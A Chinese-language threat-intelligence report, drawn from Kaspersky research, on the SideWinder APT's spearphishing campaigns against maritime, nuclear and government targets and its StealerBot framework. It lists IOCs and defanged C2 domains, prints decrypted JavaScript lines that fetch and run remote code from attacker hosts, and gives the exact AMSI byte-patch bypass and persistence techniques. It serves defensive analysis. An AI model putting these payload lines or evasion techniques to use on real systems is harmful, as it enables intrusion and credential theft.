# [APT] SideWinder APT海事与核能主题文档远程模板注入投放StealerBot框架

* **攻击类型**：APT 鱼叉式网络钓鱼（Spearphishing Attachment）· 远程模板注入（Remote Template Injection）· Microsoft Office 漏洞利用（CVE-2017-11882）/ 伪装 LNK 快捷方式执行 · DLL 侧加载与 `StealerBot` 模块化后渗透窃密框架
* **活跃时间与地区**：2012 年起活跃（本次双篇报告重点追踪 2024 年上半年至 2024 年下半年持续行动，分别于 2024 年 10 月及 2025 年 3 月披露；样本对抗更新周期短至 5 小时以内） · 南亚与东南亚（孟加拉国、柬埔寨、印度尼西亚、缅甸、尼泊尔、巴基斯坦、菲律宾、斯里兰卡、越南、马尔代夫等）、中东与非洲（吉布提、埃及、约旦、阿联酋、沙特阿拉伯、土耳其、莫桑比克、阿尔及利亚、卢旺达、乌干达、摩洛哥等），并在中国、印度、阿富汗、保加利亚、奥地利、法国等地针对外交、政府、军方、海事港口、物流及核能相关机构开展攻击 · 披露 22 份恶意 Office 文档 MD5、5 份 RTF MD5、2 份 LNK MD5、14 份 `Backdoor Loader` MD5、10 份 `StealerBot` 及 `Service Hijack` 组件 MD5，以及上百个仿冒官方与投递域名
* **涉事软件与样本**：
  * **诱饵文档与 ZIP/LNK 载体**：
    * 伪装公共政务与行业新闻的 OOXML 文档（如 `Nepal Oil Corporation (NOC).docx`，MD5 `71F11A359243F382779E209687496EE2`；以及核电站/核能监管、海事与港口管理局、外交政务、保加利亚租车、车库收购、3D 动作冒险游戏 `"Galactic Odyssey"` 自由职业邀约等主题文档）
    * 伪装双扩展名 LNK 压缩包：`moavineen-e-hujjaj hajj-2024.zip` (`MOAVINEEN-E-HUJJAJ HAJJ-2024.docx.lnk`)、`NIMA Invitation.zip` (`NIMA Invitation.doc.lnk`)、`Special Envoy Speech at NCA.zip` (`Special Envoy Speech at NCA.jpg .lnk`，MD5 `2f4ba98dcd45e59fca488f436ab13501`)、`දින සංශෝධන කර ගැනිම.zip` (`දින සංශෝධන කර ගැනිම .lnk`，MD5 `412b6ac53aeadb08449e41dccffb1abe`)、`offer letter.zip` (`offer letter.docx.lnk`)
  * **漏洞与脚本加载器**：武器化远程 RTF（`file.rtf`，利用 `CVE-2017-11882`）、远程 HTA 与两阶段混淆 JavaScript 加载器、.NET 下载器 `App.dll`、`ModuleInstaller.dll`（内嵌 `StealerBot_CppInstaller` 等资源）
  * **侧加载宿主与后门加载器（Backdoor Loader）**：利用合法数字签名程序侧加载恶意 DLL（早期主要为 `vssvc.exe` + `vsstrace.dll`、`WorkFolders.exe` + `propsys.dll`；2024 下半年扩展为 `JetCfg.dll`、`policymanager.dll`、`winmm.dll`、`xmllite.dll`、`dcntel.dll`、`UxTheme.dll` 及针对特定目标的 C++ 变体，并含服务劫持链路 `vm3dservice.exe` / `Manage.exe` + `SyncBotServiceHijack.dll` -> `fsquirt.exe` / `write.exe` + `devobj.dll`）
  * **核心后渗透框架（StealerBot）**：.NET 模块化内存木马，含 `Orchestrator`（`3a036a1846bfeceb615101b10c7c910e`）及 8 类已知插件：`Keylogger` (`0xca`)、`Live Console` (`0xcb`)、`Screenshot Grabber` (`0xd0`)、`File Stealer` (`0xd4`)、`UACBypass` (`0xd6`)、`RDP Credential Stealer` (`0xe0`，注入 `mstsc.exe` 加载 `mscorlib`)、`Token Grabber` (`0xe1`，依赖 `Newtonsoft.Json`、`System.Data.SQLite` 等窃取 Chrome Cookie 与 Facebook/LinkedIn/Google 令牌)、`Credential Phisher`（注入 `explorer.exe` 加载 `credsphisher.dll`）
  * **核心仿冒与 C2 域名（部分）**：`dgtk.depo-govpk[.]com`、`mofa-gov-sa.direct888[.]net`、`mora.healththebest[.]com`、`dynamic.nactagovpk[.]org`、`nventic[.]info`、`pafgovt[.]com`、`split.tyoin[.]biz`、`portdedjibouti[.]live`、`portdjibouti[.]pmd-office[.]org`、`portdedjibouti[.]shipping-policy[.]info`、`cabinet-division-pk[.]fia-gov[.]com`、`paknavy-govpk[.]net`、`mshealthcheck[.]live`、`pdfrdr-update[.]com`、`tsinghua-edu[.]tech` 等（通过 Hostinger、Namecheap、Hosting Concepts 注册，短租于 HZ Hosting、BlueVPS、GhostNET）
  * **关键 IOC 哈希（MD5，部分代表）**：
    * 2024 下半年文档：`e9726519487ba9e4e5589a8a5ec2f933`、`d36a67468d01c4cb789cd6794fb8bc70`、`313f9bbe6dac3edc09fe9ac081950673`、`bd8043127abe3f5cfa61bd2174f54c60`、`e0bce049c71bc81afe172cd30be4d2b7`、`872c2ddf6467b1220ee83dca0e118214`、`3d9961991e7ae6ad2bae09c475a1bce8`、`a694ccdb82b061c26c35f612d68ed1c2`、`f42ba43f7328cbc9ce85b2482809ff1c`
    * 2024 上半年文档：`6cf6d55a3968e2176db2bba2134bbe94`、`c87eb71ff038df7b517644fa5c097eac`、`8202209354ece5c53648c52bdbd064f0`、`5cc784afb69c153ab325266e8a7afaf4`、`3a6916192106ae3ac7e55bd357bc5eee`
    * 2024 下半年 Backdoor Loader：`0216ffc6fb679bdf4ea6ee7051213c1e`、`433480f7d8642076a8b3793948da5efe`
    * StealerBot 核心组件：`3a036a1846bfeceb615101b10c7c910e` (`Orchestrator`)、`47f51c7f31ab4a0d91a0f4c07b2f99d7` (`Keylogger`)、`f3058ac120a2ae7807f36899e27784ea` (`Screenshot grabber`)、`0fbb71525d65f0196a9bfbffea285b18` (`File stealer`)、`1ed7ad166567c46f71dc703e55d31c7a` (`Live Console`)、`2f0e150e3d6dbb1624c727d1a641e754` (`RDP Credential Stealer`)、`bf16760ee49742225fdb2a73c1bd83c7` (`mscorlib.dll`)、`b3650a88a50108873fc45ad3c249671a` (`Token Grabber`)、`4c40fcb2a12f171533fc070464db96d1` (`Credential Phisher`)、`eef9c0a9e364b4516a83a92592ffc831` (`UACBypass`)

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：面向海事、核能与外交机构投递定制化公文或宗教/聘用主题 ZIP 鱼叉邮件

* **行为序列与强迫交互**：
  1. 攻击者通过鱼叉式钓鱼邮件向政府部委、外交使团、军队、海事港口及物流企业、核电站与核能机构（2024 年重点扩展至吉布提、埃及、阿联酋等海事与非洲目标及南亚核能目标）投递恶意附件。
  2. 附件主要采用两类高针对性伪装：
     * **定制主题 OOXML 文档（DOCX / XLSX）**：直接抓取目标国官网或公开新闻内容填充文档正文，使受害者误以为是真实业务文件。例如面向尼泊尔目标的 `Nepal Oil Corporation (NOC).docx` 直接照搬尼泊尔行政学院官网新闻；针对核能与海事目标则分别使用核电站/核能监管议题、港口管理局与海运政策议题文档；此外亦存在保加利亚租车信息、车库购买意向、以及面向自由游戏开发者的 3D 动作冒险游戏 `"Galactic Odyssey"` 工作邀约等通用诱饵。
     * **压缩包内嵌双扩展名 LNK**：以重要公共/宗教事件或公函命名的 ZIP 压缩包（如朝觐事务 `moavineen-e-hujjaj hajj-2024.zip`、`NIMA Invitation.zip`、`Special Envoy Speech at NCA.zip`、僧伽罗语“修改日期” `දින සංශෝධන කර ගැනිම.zip`、`offer letter.zip`），内部封装伪装成 `.docx`/`.doc`/`.jpg` 图标的 `.lnk` 快捷方式文件。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术与真实诱饵命名】**
> * 诱饵文档直接嵌入来自官方/公开网页的真实新闻与业务内容以博取受害者信任，例如 `"Nepal Oil Corporation (NOC).docx"` 复制自 `nasc.org.np` 的财务管理与审计官员培训结业新闻；另有一份诱饵面向自由职业游戏开发者提供名为 `"Galactic Odyssey"` 的 3D 动作冒险游戏开发工作机会（"another document offering a freelance video game developer a job working on a 3D action-adventure game called “Galactic Odyssey”"）。
> * 压缩包及 LNK 诱饵高频借用朝觐、特使演讲、会议邀请与录用通知等紧迫或权威主题命名，包括 `"moavineen-e-hujjaj hajj-2024.zip"`（内部 `MOAVINEEN-E-HUJJAJ HAJJ-2024.docx.lnk`）、`"NIMA Invitation.zip"`、`"Special Envoy Speech at NCA.zip"`、`"දින සංශෝධන කර ගැනිම.zip (Amending dates)"` 及 `"offer letter.zip"`。

![阶段 1 实景（报告原图）：2024 年 SideWinder 在海事与物流行业攻击的目标国家与地区分布图（埃及、吉布提、阿联酋、孟加拉国、柬埔寨、越南）](../assets/report_screenshots/p5_apt/securelist-com-9b249e18f7_e208f26d.png)

#### 阶段 2：远程模板注入拉取 RTF 漏洞文件并借助 `mshta.exe` 执行多阶段脚本

* **行为序列与强迫交互**：
  1. 若受害者双击打开诱饵 DOCX/XLSX 文档，文档内预设的远程模板注入机制会自动向攻击者控制的高仿域名（如 `mofa-gov-sa.direct888[.]net`、`dgtk.depo-govpk[.]com`、`portdedjibouti[.]shipping-policy[.]info` 等）发起连接，静默下载恶意 RTF 文件（通常命名为 `file.rtf`）。
  2. RTF 文件利用 Microsoft Office 历史内存损坏漏洞（`CVE-2017-11882`）执行内嵌 Shellcode，经内存校验与环境探测后加载 `mshtml.dll` 并调用 `RunHTMLApplication` 执行解密后的 JavaScript，进而通过 `mshta.exe` 访问远端恶意 HTA URL（如 `mshta.exe https://dgtk.depo-govpk[.]com/19263687/trui`）。
  3. 若受害者解压并双击 ZIP 内的伪装 `.lnk` 文件，LNK 的目标直接指向 `C:\Windows\System32\mshta.exe` 并传入远端 HTA 地址参数（如 `"hxxps://mora.healththebest[.]com/8eee4f/mora/hta?q=0"`），跳过 Office 漏洞阶段直接触发同一套 HTA/JavaScript 加载链。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：端侧杀软探测、多分支持久化部署与侧加载加载器驻留

* **行为序列与强迫交互**：
  1. 远端 HTA 内嵌两阶段重度混淆的 JavaScript 加载器：第一阶段校验系统内存（低于 950 MB 则退出），第二阶段枚举 `%Windows%\Microsoft.NET\Framework\` 子目录设置 `COMPLUS_Version` 环境变量，并解码加载以 Base64 编码的 .NET 序列化流形式嵌入的下载器模块 `App.dll`。
  2. `App.dll`（2024 下半年升级版）通过内置 137 个安全产品进程名字典比对当前运行进程，并在未检测到卡巴斯基进程运行的情况下进一步执行 WMI 查询，收集杀毒软件名称及 `productState` 后回传至 C2；在早期链条中，`App.dll` 会根据是否安装 Avast/AVG 切换使用 `mshta.exe` 或 `pcalua.exe -a` 执行释放载荷，或从 C2 下载 XOR 加密的 `ModuleInstaller.dll`。
  3. `ModuleInstaller.dll` 解析目标 URL 参数中的安全软件标记（`q=apn`、`aspers`、拼写错误的 `Afree`、`avast`、`avg`、`orton`、`360`、`avir`），按 6 套不同感染分支收集用户名、CPU 核心数、磁盘大小、内存、主机名、内网 IP 与系统架构并上报 `dynamic.nactagovpk[.]org`，随后根据服务端下发的配置创建 `HKCU\...\Run` 启动项（如 `xcschemer` 指向 `%AppData%\xcschemer\vssvc.exe`）或计划任务（使用 `Interop.TaskScheduler.dll`），或在持久化安装分支中创建名为 `"srclink"` 的 Windows 服务（利用签名程序 `vm3dservice.exe` / `Manage.exe` 故意触发异常失败后通过服务故障恢复策略拉起 `fsquirt.exe` 或 `write.exe`）。
  4. 最终由上述合法数字签名微软/VMware 程序侧加载恶意 `Backdoor Loader`（`vsstrace.dll`、`propsys.dll`、`devobj.dll`、`JetCfg.dll`、`policymanager.dll`、`winmm.dll`、`xmllite.dll`、`dcntel.dll`、`UxTheme.dll` 等），并在内存中通过单字节修补 `amsi.dll` 的 `AmsiScanBuffer` 绕过 AMSI 检测。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：无文件内存驻留 `StealerBot` 窃密框架与系统凭据弹窗强迫钓鱼

* **行为序列与强迫交互**：
  1. `Backdoor Loader` 扫描当前目录寻找无扩展名的加密载荷文件，以其前 16 字节作为密钥进行 XOR 解密后作为 .NET 程序集加载到内存，调用 `Program.ctor` 启动全程无文件落盘的 `StealerBot Orchestrator`。
  2. `Orchestrator` 解析内嵌资源 `"Default"` 中的配置，启动双线程分别轮询 `C2 Modules`（验证服务端 RSA 签名后下载 Gzip+AES 加密插件）与 `C2 Gateway`（回传窃取数据），通过命名管道按模块 ID 调度各类间谍插件：
     * **键鼠与桌面监控**：`Keylogger` (`0xca`) 挂载 `SetWindowsHookEx` 记录按键、鼠标、剪贴板与活动窗口标题；`Screenshot Grabber` (`0xd0`) 周期性截取主屏幕画面。
     * **敏感文件与浏览器令牌窃取**：`File Stealer` (`0xd4`) 扫描本地及可移动磁盘中的 `.ppk,.doc,.docx,.xls,.xlsx,.ppt,.zip,.pdf` 文件（含 PuTTY 私钥）；`Token Grabber` (`0xe1`) 释放 `Newtonsoft.Json` 与 `System.Data.SQLite` 窃取 Chrome Cookie 及 Facebook、LinkedIn、Google（Gmail、Google Drive 等）认证令牌。
     * **交互式控制台与 RDP 劫持**：`Live Console` (`0xcb`) 在 Win10 >= 17763 上通过伪控制台启动 `cmd.exe` 提供反向 Shell、添加 Defender 排除项及感染同机其他用户；`RDP Credential Stealer` (`0xe0`) 监控 `mstsc.exe` 启动并向其注入 `mscorlib`，Hook `SspiCli.dll` 的 `SspiPrepareForCredRead`、`CryptProtectMemory` 与 `CredIsMarshaledCredentialW` 拦截服务器名、用户名与密码，经管道 `c63hh148d7c9437caa0f5850256ad32c` 回传。
     * **Windows 凭据强迫弹窗钓鱼（Credential Phisher）与 UAC 提权**：创建管道 `a21hg56ue2c2365cba1g9840256ad31c` 并将 Shellcode 注入 `explorer.exe`，加载 `credsphisher.dll` 调用系统原生 API `CredUIPromptForWindowsCredentialsW` 向当前桌面用户弹出 Windows 凭据输入框；用户输入后立即调用 `LogonUserW` 校验账号密码真伪——**若输入错误或被拒绝，弹窗将持续循环弹出直至获得有效 Windows 凭据**；另配合 `UACBypass` (`0xd6`) 依据系统版本与杀软环境（如检测到卡巴斯基或 360 时切换利用 `IElevatedFactoryServer` COM 对象或 `slui.exe` 劫持，默认利用 `CMSTP`）实现高权限提权。
* **真实诱骗原话 / 界面文案**：

> **【原生系统凭据框强迫钓鱼机制（技术还原）】**
> * `StealerBot` 的 `Credential Phisher` 模块注入 `explorer.exe` 后调用 `CredUIPromptForWindowsCredentialsW` 弹出 Windows 系统凭据认证提示框诱骗用户输入本机登录口令，并结合 `LogonUserW` 实时验证；若用户输入错误密码，恶意模块会反复弹出凭据框直到验证成功为止（"If the user enters incorrect credentials, the malware continues to display the prompt until it receives a valid password."）。

---

### 真实样本静态逆向与代码对抗特征

* **RTF Shellcode 与 `mshta.exe` 远端执行代码**：
  * 2024 上半年 RTF Shellcode 会通过 `GlobalMemoryStatusEx`（内存 < 2GB 退出）、`CPUID`（非 Intel/AMD 退出）和加载 `dotnetlogger32.dll`（存在即退出）规避沙箱，随后截断拼接字符串解析 `mshtml.dll!RunHTMLApplication` 与 `GetCommandLineW`，以 `0x12` XOR 解密内嵌 JS 覆写当前进程命令行：
    ```javascript
    javascript:eval("v=ActiveXObject;x=new v(\"WinHttp.WinHttpRequest.5.1\");x.open(\"GET\",\"hxxps://mofa-gov-sa.direct888[.]net/015094_consulategz\",false);x.Send();eval(x.ResponseText);window.close()")
    ```
  * 2024 下半年升级版 Shellcode 改用 `GlobalMemoryStatusEx` 与尝试加载 `nlssorting.dll`（成功即终止）进行反分析，内嵌 JS 直接调用 `mshta.exe` 拉取远端 HTA：
    ```javascript
    javascript:eval("var gShZVnyR = new ActiveXObject('WScript.Shell');gShZVnyR.Run('mshta.exe https://dgtk.depo-govpk[.]com/19263687/trui',0);window.close();")
    ```
  * LNK 载荷关键结构示例（`MOAVINEEN-E-HUJJAJ HAJJ-2024.docx.lnk`）：`Link Target: C:\Windows\System32\mshta.exe`、`Command Line Arguments: "hxxps://mora.healththebest[.]com/8eee4f/mora/hta?q=0"`、`Icon File Name: %systemroot%\System32\moricons.dll`、`Machine ID: desktop-84bs21b`。
* **AMSI 内存单字节绕过与无扩展名加载（Backdoor Loader）**：
  * 使用控制流平坦化（Control Flow Flattening）、随机长字符串重命名方法/资源，并将关键字符串经 XOR + Triple DES 加密存放在资源中；运行后先 `Sleep(100s)` 并对比前后系统时间差（不足 90.5 秒则退出以对抗沙箱时间加速）。
  * 解析 `amsi.dll` 导出表定位 `AmsiScanBuffer`，修改内存保护属性并在 RVA `0x337D` 处仅修补 1 个字节：将 `0x74`（`JZ`）改为 `0x75`（`JNZ`），迫使合法缓冲区直接跳转返回 `0x80070057`（`E_INVALIDARG`）并使 AMSI 扫描结果恒为 `0`（`AMSI_RESULT_CLEAN`）。
  * 2024 下半年发现新增 C++ 版 `Backdoor Loader`，无反分析混淆但硬编码针对特定受害者用户名的载荷路径，例如：`C:\Users\[REDACTED]\AppData\Roaming\valgrind\[REDACTED FILE NAME].[REDACTED EXTENSION]`。
* **服务故障恢复劫持持久化（`InstallerPayload` / `InstallerPayload_NET`）**：
  * 向 `%systemroot%\srclinks\` 释放微软/VMware 合法签名程序并创建自动启动服务 `"srclink"` 指向 `C:\WINDOWS\srclinks\vm3dservice.exe`（或 `Manage.exe`）。
  * 侧加载的 `winmm.dll`（内部名 `SyncBotServiceHijack.dll`）导出全部系统 `winmm.dll` 函数并全部指向“休眠 10 秒后主动抛出错误异常终止进程”的逻辑；Windows 服务管理器捕获服务失败后触发恢复动作，自动拉起 `%systemroot%\srclinks\fsquirt.exe`（或 `write.exe`）从而侧加载 `devobj.dll`（或 `propsys.dll`）。
* **内存 Hook `LoadLibraryA` 与 `StealerBot` 管道/协议架构**：
  * `Downloader` 在 Windows 10 及以上系统向 `kernel32` 内存中的 `LoadLibraryA` 写入 Hook 跳转到 `.data` 节的小段 Shellcode，随后调用 `LoadLibraryA("aepic.dll")`；Shellcode 对比参数前 8 字节是否为 `"aepic.dl"`，命中则直接跳转执行拼接后的组合载荷 `stg64 + <size> + rlfr + <delimiter> + inpl64`。
  * `StealerBot` 内部包含硬编码错误提示字符串 `"Infected User is already logged in, use install dynx command from stealer bot for installation"`，证实了家族内部命名；服务端返回消息头采用与配置文件相同的 XOR 算法加密、载荷采用 Gzip + AES 加密并附带服务端 RSA 私钥签名（客户端通过 `RSACryptoServiceProvider.VerifyHash` 验签）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Kaspersky Securelist: SideWinder Updates Toolset & Targets Nuclear Sector](https://securelist.com/sidewinder-apt-updates-its-toolset-and-targets-nuclear-sector/115847)
  * [Kaspersky Securelist: SideWinder Post-Exploitation Framework](https://securelist.com/sidewinder-apt/114089)
